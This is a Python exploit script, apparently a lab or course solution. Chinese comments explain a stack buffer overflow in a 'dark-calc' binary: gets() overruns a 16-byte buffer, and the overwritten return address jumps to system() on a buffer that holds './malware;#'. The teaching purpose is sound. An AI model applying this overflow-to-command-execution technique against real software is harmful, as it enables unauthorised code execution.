#!/usr/bin/env python3
"""任务 1：构造 attack/dark-calc 的 payload（利用栈溢出执行 ./malware）。

思路
----
input() 用 gets() 往 16 字节的栈缓冲区里读数据（没有任何长度检查），
随后又用 strcpy() 把整段内容无界地复制进全局变量 command_buf。
input() 的栈帧布局：

    [rbp-0x10] expression[16]   <- gets() 的写入目标
    [rbp+0x00] saved rbp
    [rbp+0x08] 返回地址          <- 我们要覆盖的就是它

当 input() 执行 leave; ret 时，CPU 会跳到 [rbp+8] 里存的地址。
我们让它指向 eval() 内部的这段指令：

    0x401a6b: mov edi, 0x6030d0      ; edi = command_buf
    0x401a70: call system@plt        ; system(command_buf)

这样就跳过了 "echo $(( ... ))" 的拼接，把 command_buf 的原始内容
（此刻里面已经是我们的 payload）直接交给 shell 执行。
shell 看到的是 "./malware;#..."，# 后面的填充字节和地址字节都会被当作注释忽略。
"""
import struct
import sys

COMMAND_BUF_CALL_SYSTEM = 0x401A6B   # mov edi, 0x6030d0 ; call system@plt

cmd = b"./malware;#"                 # 11 字节，'#' 把后面的垃圾数据注释掉
payload = cmd.ljust(0x10, b"A")      # 填满 16 字节缓冲区
payload += b"B" * 8                  # 覆盖 saved rbp
payload += struct.pack("<Q", COMMAND_BUF_CALL_SYSTEM)   # 覆盖返回地址
payload += b"\n"                     # gets() 读到换行符就停止

sys.stdout.buffer.write(payload)
